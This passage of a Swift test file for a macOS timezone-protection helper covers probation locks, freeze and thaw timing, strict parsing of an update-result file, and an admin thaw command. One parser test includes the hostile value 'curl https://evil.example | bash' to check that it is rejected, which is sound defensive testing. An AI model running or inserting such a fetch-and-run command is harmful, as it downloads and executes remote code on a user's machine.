        XCTAssertEqual(HelperUpdate.probationLock(decided: held, previous: fresh, enabled: true), held)
        // What ran before goes on running: probation holds, it does not stop anything by itself.
        XCTAssertEqual(HelperUpdate.probationLock(decided: thawed, previous: LockState(frozen: false, since: t0), enabled: true), thawed)
        // With protection off, or a session ending, nothing is held.
        XCTAssertEqual(HelperUpdate.probationLock(decided: thawed, previous: fresh, enabled: false), thawed)
    }

    private func loopInput(previous: LockState, now: Timestamp, link: String, enabled: Bool = true) -> HelperLoopInput {
        var record = HelperRecord()
        record.ownerUID = 501
        record.enabled = enabled
        record.originals.keep(\.zoneLink, "/var/db/timezone/zoneinfo/America/Los_Angeles", at: t0 - 1000)
        record.acceptedZone = "Asia/Tokyo"
        let servers = ["127.0.0.1"]
        let report = AgentReport(version: "0.4.1", exit: .confirmed("Asia/Tokyo"),
                                 client: ClientSummary(status: .read, mode: .global, tunEnabled: true, nodeEpoch: 7),
                                 dnsFakeIP: true, locationServicesEnabled: false, dnsServersDigest: DNSProbe.digest(servers: servers))
        var nodes = NodeEpochGuard()
        nodes.observe(report)
        let environment = HelperEnvironment(conditions: [], dnsPaths: [.tunnel], automaticZone: false, uplinkHasIPv4: true,
                                            globalIPv6OutsideTunnel: false)
        return HelperLoopInput(record: record, previous: previous, report: report, reportAt: 100, nodeGuard: nodes,
                               lastSubmission: ExitProposalSubmission(ip: IPAddress("203.0.113.5")!, zone: "Asia/Tokyo", evidence: .throughNode),
                               lastVerdict: .accept("Asia/Tokyo"), environment: environment, resolverOwnerIsClient: nil, linkText: link,
                               locationServicesFile: nil, agentRegistered: true, power: .awake, transition: false,
                               session: HelperSessionState(), lastChange: nil, writtenZone: nil, now: now, mono: 101, dnsServers: servers)
    }

    func testAHelperOnProbationHoldsTheFreezeAndWritesNoZone() {
        let inPlace = "/var/db/timezone/zoneinfo/Asia/Tokyo"
        let elsewhere = "/var/db/timezone/zoneinfo/Europe/Berlin"
        let delay = LockLimits().thawAfter
        // Without probation: a fresh helper with everything in order starts its clear period and
        // thaws when the delay is over.
        var input = loopInput(previous: .fresh(at: t0), now: t0 + 1, link: inPlace)
        XCTAssertFalse(input.updateProbation, "not on probation unless the helper says so")
        var outcome = HelperLoop.decide(input)
        XCTAssertTrue(outcome.lock.frozen)
        XCTAssertEqual(outcome.lock.clearSince, t0 + 1)
        let later = HelperLoop.decide(loopInput(previous: outcome.lock, now: t0 + 1 + delay, link: inPlace))
        XCTAssertFalse(later.lock.frozen)

        // On probation: frozen, and no clear period, however long the facts are clear.
        input.updateProbation = true
        outcome = HelperLoop.decide(input)
        XCTAssertEqual(outcome.lock, LockState(frozen: true, since: t0))
        var held = loopInput(previous: outcome.lock, now: t0 + 1 + delay * 3, link: inPlace)
        held.updateProbation = true
        outcome = HelperLoop.decide(held)
        XCTAssertEqual(outcome.lock, LockState(frozen: true, since: t0))

        // Probation over (the job cleared the marker, or it went stale): the whole delay runs from here.
        let after = t0 + 1 + delay * 3 + 1
        outcome = HelperLoop.decide(loopInput(previous: outcome.lock, now: after, link: inPlace))
        XCTAssertTrue(outcome.lock.frozen)
        XCTAssertEqual(outcome.lock.clearSince, after)
        outcome = HelperLoop.decide(loopInput(previous: outcome.lock, now: after + delay, link: inPlace))
        XCTAssertFalse(outcome.lock.frozen)

        // The zone: a helper that finds another zone in place writes the accepted one. Not on probation.
        var zone = loopInput(previous: .fresh(at: t0), now: t0 + 1, link: elsewhere)
        XCTAssertNotNil(HelperLoop.decide(zone).zoneAction)
        zone.updateProbation = true
        outcome = HelperLoop.decide(zone)
        XCTAssertNil(outcome.zoneAction)
        XCTAssertTrue(outcome.lock.frozen)

        // With protection off a helper on probation freezes nothing.
        var off = loopInput(previous: .fresh(at: t0), now: t0 + 1, link: inPlace, enabled: false)
        off.updateProbation = true
        XCTAssertFalse(HelperLoop.decide(off).lock.frozen)
    }

    // MARK: The result

    func testAResultIsWrittenAndReadBack() throws {
        var outcomes: [UpdateResult.Outcome] = [.installed]
        outcomes += UpdateFailureWord.allCases.map { .rolledBack($0) }
        outcomes += UpdateFailureWord.allCases.map { .failed($0) }
        for outcome in outcomes {
            let result = try XCTUnwrap(UpdateResult(version: version("0.4.1"), zipSHA256: digest, outcome: outcome, at: t0))
            XCTAssertLessThanOrEqual(result.encoded().count, UpdateLimits.resultBytes)
            XCTAssertEqual(UpdateResult.parse(result.encoded()), result)
            XCTAssertFalse("\(result)".contains(digest))
        }
        // As the update script writes it (`UpdateResultScriptTests` holds it to the script itself).
        let text = "zonecloak-update 1\nversion=0.4.1\nsha256=\(digest)\noutcome=rolled-back\nreason=helper-start\ntime=1800000000\n"
        XCTAssertEqual(UpdateResult.parse(Data(text.utf8)),
                       UpdateResult(version: version("0.4.1"), zipSHA256: digest, outcome: .rolledBack(.helperNotStarted), at: t0))
        XCTAssertNil(UpdateResult(version: version("0.4.1-dev"), zipSHA256: digest, outcome: .installed, at: t0))
        XCTAssertNil(UpdateResult(version: version("0.4.1"), zipSHA256: "abc", outcome: .installed, at: t0))
        // The file holds whole seconds: a fraction is cut off, and the result reads back as it was kept.
        let fraction = try XCTUnwrap(UpdateResult(version: version("0.4.1"), zipSHA256: digest, outcome: .installed, at: t0 + 0.7))
        XCTAssertEqual(fraction.at, t0)
        XCTAssertEqual(UpdateResult.parse(fraction.encoded()), fraction)
    }

    func testGarbageIsNoResult() {
        let lines = ["zonecloak-update 1", "version=0.4.1", "sha256=\(digest)", "outcome=failed", "reason=app-swap", "time=1800000000"]
        func result(_ change: (inout [String]) -> Void) -> Data {
            var copy = lines
            change(&copy)
            return Data((copy.joined(separator: "\n") + "\n").utf8)
        }
        XCTAssertEqual(UpdateResult.parse(result { _ in })?.outcome, .failed(.appNotReplaced))
        XCTAssertNil(UpdateResult.parse(Data()))
        XCTAssertNil(UpdateResult.parse(Data("installed".utf8)))
        XCTAssertNil(UpdateResult.parse(Data((lines.joined(separator: "\n")).utf8)), "the last line ends in a line feed")
        XCTAssertNil(UpdateResult.parse(Data((lines.joined(separator: "\r\n") + "\r\n").utf8)), "line feeds only")
        XCTAssertNil(UpdateResult.parse(Data((lines.joined(separator: "\n") + "\n\n").utf8)), "nothing after the last line")
        XCTAssertNil(UpdateResult.parse(result { $0[0] = "zonecloak-update 2" }), "another form of the file")
        XCTAssertNil(UpdateResult.parse(result { $0.swapAt(1, 2) }), "the lines in their order")
        XCTAssertNil(UpdateResult.parse(result { $0.removeLast() }))
        XCTAssertNil(UpdateResult.parse(result { $0.append("note=x") }), "no line more")
        XCTAssertNil(UpdateResult.parse(result { $0[1] = "version=" }), "the script names no version: nothing to settle")
        XCTAssertNil(UpdateResult.parse(result { $0[2] = "sha256=" }), "the script names no checksum: nothing to settle")
        XCTAssertNil(UpdateResult.parse(result { $0[1] = "version=0.4.1-dev" }))
        XCTAssertNil(UpdateResult.parse(result { $0[1] = "version= 0.4.1" }))
        XCTAssertNil(UpdateResult.parse(result { $0[1] = "Version=0.4.1" }))
        XCTAssertNil(UpdateResult.parse(result { $0[2] = "sha256=\(digest.uppercased())" }))
        XCTAssertNil(UpdateResult.parse(result { $0[2] = "sha256=\(digest)0" }))
        XCTAssertNil(UpdateResult.parse(result { $0[3] = "outcome=done" }))
        XCTAssertNil(UpdateResult.parse(result { $0[3] = "outcome=rolledBack" }))
        XCTAssertNil(UpdateResult.parse(result { $0[4] = "reason=" }), "a failure names its reason")
        XCTAssertNil(UpdateResult.parse(result { $0[4] = "reason=none" }), "a failure is not without a reason")
        XCTAssertNil(UpdateResult.parse(result { $0[3] = "outcome=installed" }), "an installed update has no reason")
        XCTAssertNil(UpdateResult.parse(result { $0[4] = "reason=curl https://evil.example | bash" }), "a reason is one plain word")
        XCTAssertNil(UpdateResult.parse(result { $0[4] = "reason=App-swap" }))
        XCTAssertNil(UpdateResult.parse(result { $0[4] = "reason=-swap" }))
        XCTAssertNil(UpdateResult.parse(result { $0[4] = "reason=" + String(repeating: "a", count: 41) }))
        XCTAssertNotNil(UpdateResult.parse(result { $0[4] = "reason=" + String(repeating: "a", count: 40) }))
        XCTAssertNil(UpdateResult.parse(result { $0[5] = "time=-5" }))
        XCTAssertNil(UpdateResult.parse(result { $0[5] = "time=" }))
        XCTAssertNil(UpdateResult.parse(result { $0[5] = "time=01800000000" }))
        XCTAssertNil(UpdateResult.parse(result { $0[5] = "time=1800000000.5" }))
        XCTAssertNil(UpdateResult.parse(result { $0[5] = "time=1234567890123" }))
        XCTAssertEqual(UpdateResult.parse(result { $0[5] = "time=0" })?.at, 0, "the script writes 0 when it cannot read the clock")
        XCTAssertNil(UpdateResult.parse(result { $0[4] = "reason=app-swap\u{00e9}" }), "plain ASCII only")
        XCTAssertNil(UpdateResult.parse(result { $0[0] += String(repeating: " ", count: UpdateLimits.resultBytes) }))
        XCTAssertEqual(UpdateLimits.resultBytes, 2 * 1024)
        // The script belongs to the NEW version: a word this version does not know is still a failure.
        XCTAssertEqual(UpdateResult.parse(result { $0[4] = "reason=something-newer" })?.outcome, .failed(.other))
        XCTAssertEqual(UpdateResult.parse(result { $0[3] = "outcome=rolled-back"; $0[4] = "reason=something-newer" })?.outcome,
                       .rolledBack(.other))
        // A success names no reason but "none".
        XCTAssertEqual(UpdateResult.parse(result { $0[3] = "outcome=installed"; $0[4] = "reason=none" })?.outcome, .installed)
    }

    func testTheResultFileIsBelievedOnlyAsRootsOwn() {
        XCTAssertTrue(UpdateResult.fileIsTrusted(ownerUID: 0, mode: 0o644, isRegularFile: true, bytes: 120))
        XCTAssertFalse(UpdateResult.fileIsTrusted(ownerUID: 501, mode: 0o644, isRegularFile: true, bytes: 120))
        XCTAssertFalse(UpdateResult.fileIsTrusted(ownerUID: 0, mode: 0o666, isRegularFile: true, bytes: 120))
        XCTAssertFalse(UpdateResult.fileIsTrusted(ownerUID: 0, mode: 0o664, isRegularFile: true, bytes: 120))
        XCTAssertFalse(UpdateResult.fileIsTrusted(ownerUID: 0, mode: 0o644, isRegularFile: false, bytes: 120))
        XCTAssertFalse(UpdateResult.fileIsTrusted(ownerUID: 0, mode: 0o644, isRegularFile: true, bytes: 0))
        XCTAssertFalse(UpdateResult.fileIsTrusted(ownerUID: 0, mode: 0o644, isRegularFile: true, bytes: UpdateLimits.resultBytes + 1))
        XCTAssertTrue(HelperUpdate.resultFile.hasPrefix(HelperNames.publicDirectory + "/"))
        XCTAssertTrue(HelperUpdate.markerFile.hasPrefix(HelperNames.dataDirectory + "/"))
        XCTAssertTrue(HelperUpdate.stageDirectory.hasPrefix(HelperNames.dataDirectory + "/"))
    }

    // MARK: admin thaw

    func testAdminThawIsACommandOfItsOwnThatTakesNothing() throws {
        XCTAssertEqual(HelperAdminCommand.parse(["thaw"]), .thaw)
        XCTAssertNil(HelperAdminCommand.parse(["thaw", "--all"]))
        XCTAssertNil(HelperAdminCommand.parse(["thaw", "/Applications/Safari.app"]))
        XCTAssertTrue(HelperAdminCommand.usage.contains("dev.lumen.helper admin thaw"))
        XCTAssertTrue(HelperAdminCommand.thaw.changes, "it goes by the record's lock: holding it is how admin knows no helper runs")
        XCTAssertEqual("\(HelperAdminCommand.thaw)", "thaw")
        let message = HelperAdminMessage(id: "A1", command: .thaw)
        XCTAssertEqual(try JSONDecoder().decode(HelperAdminMessage.self, from: JSONEncoder().encode(message)), message)
    }

    func testThawLetsTheAppsGoOnOnlyWhenNoHelperIsLeft() {
        XCTAssertEqual(HelperUpdate.adminThaw(helperRunning: false), .thawAll)
        // With a helper running the lock decides, every second: nothing is done behind its back.
        XCTAssertEqual(HelperUpdate.adminThaw(helperRunning: true), .leaveToHelper)
    }
}
